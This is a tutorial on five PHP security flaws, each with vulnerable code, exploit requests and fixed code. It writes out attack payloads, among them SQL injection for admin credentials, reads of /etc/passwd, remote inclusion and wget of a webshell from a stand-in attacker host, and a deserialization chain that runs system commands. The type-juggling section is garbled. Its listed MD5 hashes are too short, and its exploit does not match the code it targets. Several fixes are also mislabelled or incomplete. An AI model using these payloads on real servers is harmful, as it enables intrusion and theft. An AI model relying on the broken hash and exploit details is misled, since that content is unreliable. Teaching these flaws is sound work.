# PHP Security Vulnerabilities

---

## Case 1: SQL Injection via mysqli

### Vulnerable Code

```php
<?php
$id = $_GET['id'];
$result = mysqli_query($conn, "SELECT * FROM users WHERE id = " . $id);
$user = mysqli_fetch_assoc($result);
```

### Explanation

Direct string concatenation of `$_GET['id']` into the query string allows SQL injection. PHP's loose typing means even integer fields are vulnerable if quotes are omitted. An attacker can supply any SQL fragment.

### Exploitation

```
GET /user.php?id=1 UNION SELECT username, password FROM admins
```

The query becomes:

```sql
SELECT * FROM users WHERE id = 1 UNION SELECT username, password FROM admins
```

Admin credentials are returned alongside the normal result. Data exfiltration, authentication bypass, and data destruction are all possible.

### Fixed Code

```php
<?php
$stmt = mysqli_prepare($conn, "SELECT * FROM users WHERE id = ?");
mysqli_stmt_bind_param($stmt, "i", $id);
mysqli_stmt_execute($stmt);
$result = mysqli_stmt_get_result($stmt);
$user = mysqli_fetch_assoc($result);
```

Prepared statements with bound parameters ensure the input is treated as data, not SQL syntax. The `"i"` type specifier also enforces integer casting.

---

## Case 2: File Inclusion (LFI/RFI)

### Vulnerable Code

```php
<?php
include($_GET['page'] . '.php');
```

### Explanation

`include()` loads and executes any file path provided by the user. The `.php` extension is appended, but null byte injection (`%00`) in older PHP versions (< 5.3.4) truncates the string, allowing arbitrary file reads. Even without null bytes, path traversal (`../`) escapes the intended directory.

### Exploitation

```
GET /index.php?page=../../../etc/passwd%00
```

On PHP < 5.3.4, `%00` null-terminates the string, so the path becomes `../../../etc/passwd`. The file contents are echoed (and executed as PHP — but `.php` extension is appended after truncation, so it's read as plaintext).

**Remote File Inclusion (RFI):**

```
GET /index.php?page=http://attacker.com/shell.txt
```

If `allow_url_include` is on, the remote file is executed as PHP, giving the attacker a webshell.

### Fixed Code

```php
<?php
$allowedPages = ['home', 'about', 'contact', 'profile'];

if (in_array($_GET['page'], $allowedPages)) {
    include(__DIR__ . '/pages/' . $_GET['page'] . '.php');
} else {
    include(__DIR__ . '/pages/404.php');
}
```

An explicit allowlist is the safest approach. The base path is hardcoded with `__DIR__`, so path traversal cannot escape the intended directory.

Alternatively, use a mapping array:

```php
$pages = [
    'home'    => 'home.php',
    'about'   => 'about.php',
    'contact' => 'contact.php',
];

$file = $pages[$_GET['page']] ?? '404.php';
include(__DIR__ . '/pages/' . $file);
```

---

## Case 3: Unsafe Deserialization

### Vulnerable Code

```php
<?php
$data = unserialize($_POST['data']);
```

### Explanation

`unserialize()` reconstructs PHP objects from a serialized string. During deserialization, PHP automatically calls magic methods like `__wakeup()`, `__destruct()`, `__toString()`, and `__call()` on the reconstructed objects. Attackers chain these magic methods across classes to achieve arbitrary code execution ("PHP object injection" or "POP chain").

### Exploitation

An attacker analyzes the application's autoloaded classes to find a POP chain. For example, if a class `Logger` has a `__destruct()` calling `$this->logFile->write()`, and another class `FileWriter` has a `write()` calling `eval($this->data)`, the attacker chains them:

```php
class Logger {
    public $logFile;
    public function __destruct() {
        $this->logFile->write("log");
    }
}

class FileWriter {
    public $data;
    public function write($msg) {
        eval($this->data); // RCE
    }
}

$payload = new Logger();
$payload->logFile = new FileWriter();
$payload->logFile->data = "system('id');";
echo serialize($payload);
// O:6:"Logger":1:{s:7:"logFile";O:10:"FileWriter":1:{s:4:"data";s:15:"system('id');";}}
```

The serialized blob is sent via `POST data=...`. On deserialization, the chain triggers `eval("system('id');")`.

### Fixed Code

```php
<?php
// Option 1: Use JSON instead of serialization
$data = json_decode($_POST['data'], true);

// Option 2: HMAC-signed serialization with allowlist
$safe = @unserialize($data, ['allowed_classes' => ['User', 'Address']]);
if ($safe === false) {
    throw new Exception("Invalid serialized data");
}
```

PHP 7.0+ supports `unserialize()` with an `allowed_classes` option that rejects any class not in the allowlist. Even better, avoid native serialization and use JSON.

---

## Case 4: Command Injection

### Vulnerable Code

```php
<?php
$host = $_GET['host'];
$output = system("ping -c 1 " . $host);
```

### Explanation

`system()` passes the entire string to the shell (`/bin/sh -c`). Shell metacharacters (`;`, `|`, `&&`, `` ` ``, `$()`) allow an attacker to inject arbitrary commands. The input is interpreted by the shell, not passed as an argument to `ping`.

### Exploitation

```
GET /ping.php?host=;cat /etc/passwd
```

The shell executes:

```bash
ping -c 1 ;cat /etc/passwd
```

The semicolon terminates the ping command, then `cat /etc/passwd` runs. More dangerous payloads:

```
GET /ping.php?host=;wget http://attacker.com/shell.php -O /var/www/shell.php
```

This downloads a webshell onto the server.

### Fixed Code

```php
<?php
$host = escapeshellarg($_GET['host']);
$output = system("ping -c 1 " . $host);
```

**Better — avoid shell entirely:**

```php
<?php
$host = $_GET['host'];

// Validate: must be a valid IP or hostname
if (!filter_var($host, FILTER_VALIDATE_IP) && !preg_match('/^[a-zA-Z0-9.-]+$/', $host)) {
    die("Invalid host");
}

$output = shell_exec("ping -c 1 " . escapeshellarg($host));
```

**Best — use a library instead of shell commands:**

```php
<?php
// Use a PHP ping library or socket functions
$host = $_GET['host'];
$ip = gethostbyname($host);
$start = microtime(true);
$ping = @fsockopen($ip, 80, $errno, $errstr, 5);
$elapsed = microtime(true) - $start;
```

Avoiding shell execution entirely eliminates command injection.

---

## Case 5: Type Juggling Authentication Bypass

### Vulnerable Code

```php
<?php
$storedHash = "0e462097431907509062922748600"; // From DB
if ($_POST['password'] == $storedHash) {
    // Grant access
}
```

### Explanation

PHP's loose comparison operator (`==`) performs type coercion. When both operands are strings in the form `"0e"` followed only by digits, PHP interprets them as scientific notation floats: `0 × 10^digits` = `0`. Any two such "magic hashes" compare as equal. This bypasses password checks when the stored hash happens to start with `0e` (common with certain inputs to `md5()` or `sha1()`).

### Exploitation

An attacker registers with a password whose hash begins with `0e`. Several values produce `0e` hashes:

| Input | MD5 Hash |
|---|---|
| `240610708` | `0e462097431907509062922748600` |
| `QNKCDZO` | `0e830400451993494058024219903` |
| `aabg7XSs` | `0e087386482638013962960694416` |

The attacker submits `password=240610708`. PHP compares:

```
"0e462097431907509062922748600" == "0e462097431907509062922748600"
```

Both are `0` in scientific notation: `0 == 0` → `true`. Authentication is bypassed.

### Fixed Code

```php
<?php
// Option 1: Strict comparison
if ($_POST['password'] === $storedHash) {
    // Grant access
}

// Option 2: Use password_hash / password_verify
$storedHash = password_hash($userInputPassword, PASSWORD_BCRYPT);
if (password_verify($_POST['password'], $storedHash)) {
    // Grant access
}
```

Strict comparison (`===`) checks type and value: a string is never equal to another string via type coercion. `password_hash()` and `password_verify()` use bcrypt internally, which is resistant to timing attacks and avoids type juggling entirely.
